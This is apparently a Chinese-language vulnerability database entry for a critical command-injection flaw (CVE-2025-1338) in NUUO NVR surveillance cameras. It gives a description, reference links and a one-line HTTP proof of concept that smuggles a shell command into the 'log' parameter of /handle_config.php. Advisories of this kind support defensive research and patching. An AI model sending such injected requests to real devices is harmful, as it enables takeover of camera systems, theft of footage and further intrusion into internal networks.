---
title: NUUO NVR 摄像机 /handle_config.php 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行
vendor: ''
product: NUUO NVR
published: '2026-02-25'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/1g8OtCLSFmHV_iIf-5qit1Wgej6c5ft9Tp7MC9cuuy-ZfpfzDD4_8kaTp24410DELJenNTatSZKCGmmiiQAyoAdcva9Ks9Khz1Fr5YNTBTKzd8g
references:
- https://nvd.nist.gov/vuln/detail/CVE-2025-1338
- https://www.cnblogs.com/0neOr2eR0/p/18726215
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/NUUO/NUUO%E6%91%84%E5%83%8F%E6%9C%BAhandle_config.php%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2025-1338
- https://cve.imfht.com/detail/CVE-2025-1338
- https://mrxn.net/jswz/nuuo-handle_site_config-rce.html
- https://www.cvedetails.com/cve/CVE-2025-1338/
- https://vuldb.com/vuln/295954
- https://github.com/advisories/GHSA-vw58-vgp6-39qx
- https://www.fortiguard.com/encyclopedia/ips/58743
- https://www.sentinelone.com/vulnerability-database/cve-2025-1338/
- https://pentest-tools.com/vulnerabilities-exploits/nuuo-devices-os-command-injection-vulnerability-feb-2025-active-check_26610
---

# NUUO NVR 摄像机 /handle_config.php 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1g8OtCLSFmHV_iIf-5qit1Wgej6c5ft9Tp7MC9cuuy-ZfpfzDD4_8kaTp24410DELJenNTatSZKCGmmiiQAyoAdcva9Ks9Khz1Fr5YNTBTKzd8g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行
- **影响产品**：NUUO NVR
- **收录日期**：2026-02-25
- **PoC 状态**：Public

## 描述

NUUO NVR摄像机 /handle_config.php 接口在处理用户输入的log参数时，未对传入的系统命令进行有效过滤和验证，导致攻击者可通过构造恶意参数直接执行任意操作系统命令。利用此漏洞，攻击者可完全控制受影响的NVR设备，进而窃取监控视频数据、篡改系统配置或将其作为内网渗透的跳板，对安防系统构成严重威胁。

## PoC

```http
GET /handle_config.php?log=;id; HTTP/1.1
```

独立文件：[`pocs/2026/2026_nuuo-nvr-摄像机-handle-config-php-命令执行漏洞.http`](../../pocs/2026/2026_nuuo-nvr-摄像机-handle-config-php-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://nvd.nist.gov/vuln/detail/CVE-2025-1338
- https://www.cnblogs.com/0neOr2eR0/p/18726215
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/NUUO/NUUO%E6%91%84%E5%83%8F%E6%9C%BAhandle_config.php%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2025-1338
- https://cve.imfht.com/detail/CVE-2025-1338
- https://mrxn.net/jswz/nuuo-handle_site_config-rce.html
- https://www.cvedetails.com/cve/CVE-2025-1338/
- https://vuldb.com/vuln/295954
- https://github.com/advisories/GHSA-vw58-vgp6-39qx
- https://www.fortiguard.com/encyclopedia/ips/58743
- https://www.sentinelone.com/vulnerability-database/cve-2025-1338/
- https://pentest-tools.com/vulnerabilities-exploits/nuuo-devices-os-command-injection-vulnerability-feb-2025-active-check_26610
